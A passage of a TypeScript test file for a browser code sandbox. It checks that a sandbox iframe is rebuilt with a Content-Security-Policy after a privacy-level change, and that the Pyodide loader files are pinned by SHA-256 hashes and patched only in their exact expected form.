        W.__FG_SERVER_INFO = { execIsolated: false };
        expect(W.getToolApproval()).toBe('high');
    });
});

// codex R304: a frame made at Routed kept its policy (no CSP) after the level was switched to Local.
describe('a privacy level change', () => {
    it('restarts a ready frame at its next call when the level changed meanwhile', async () => {
        const host = await import('../exec-sandbox-host.ts');
        host.resetSandbox();
        localStorage.setItem('fg_privacy_level', 'routed');
        const a = host.sandboxCall('js', { code: '1' });
        const fa = document.querySelector('iframe[sandbox]') as HTMLIFrameElement;
        const sent: any[] = []; fa.contentWindow!.postMessage = ((m: any) => sent.push(m)) as any;
        window.dispatchEvent(new MessageEvent('message', { source: fa.contentWindow, data: { fg: 'ready' } }));
        await vi.waitFor(() => expect(sent.some(m => m.fg === 'call')).toBe(true));
        window.dispatchEvent(new MessageEvent('message', { source: fa.contentWindow, data: { fg: 'reply', id: sent.find(m => m.fg === 'call').id, value: 'ok' } }));
        expect(await a).toBe('ok');
        localStorage.setItem('fg_privacy_level', 'local');
        const b = host.sandboxCall('js', { code: '1' }); b.catch(() => {});
        const fb = document.querySelector('iframe[sandbox]') as HTMLIFrameElement;
        expect(fb).not.toBe(fa);
        expect(frameDoc(fb)).toMatch(/Content-Security-Policy/);
        localStorage.removeItem('fg_privacy_level');
        host.resetSandbox();
    });
});

describe('Pyodide integrity pins (ZE27a)', () => {
    it('are for the Pyodide version in use and name every file the loader runs', async () => {
        const { PYODIDE_PINS, PYODIDE_VERSION } = await import('../pyodide/pyodide-version.ts');
        expect(PYODIDE_PINS.version).toBe(PYODIDE_VERSION);   // a version bump without new hashes fails here, and at run time (the worker refuses to start)
        expect((await import('../pyodide/pyodide-version.ts')).PYODIDE_MJS_PIN).toMatch(/^[0-9a-f]{64}$/);
        expect(Object.keys(PYODIDE_PINS.files).sort()).toEqual(['pyodide-lock.json', 'pyodide.asm.js', 'pyodide.asm.wasm', 'pyodide.js', 'python_stdlib.zip']);
        for (const h of Object.values(PYODIDE_PINS.files)) expect(h).toMatch(/^[0-9a-f]{64}$/);
    });
    it('patchLoaderModule redirects the one script import of the pinned module, and refuses any other text', async () => {
        const { patchLoaderModule } = await import('../pyodide/pyodide-pinned.ts');
        const pinned = 'x;I=o(async e=>await import(e),"loadScript");y';
        expect(patchLoaderModule(pinned)).toBe('x;I=o(async e=>await import(globalThis.__fgPyodideUrl(e)),"loadScript");y');
        expect(() => patchLoaderModule('a different loader')).toThrow(/not the pinned one/);
        expect(() => patchLoaderModule(pinned + pinned)).toThrow(/not the pinned one/);
    });
});
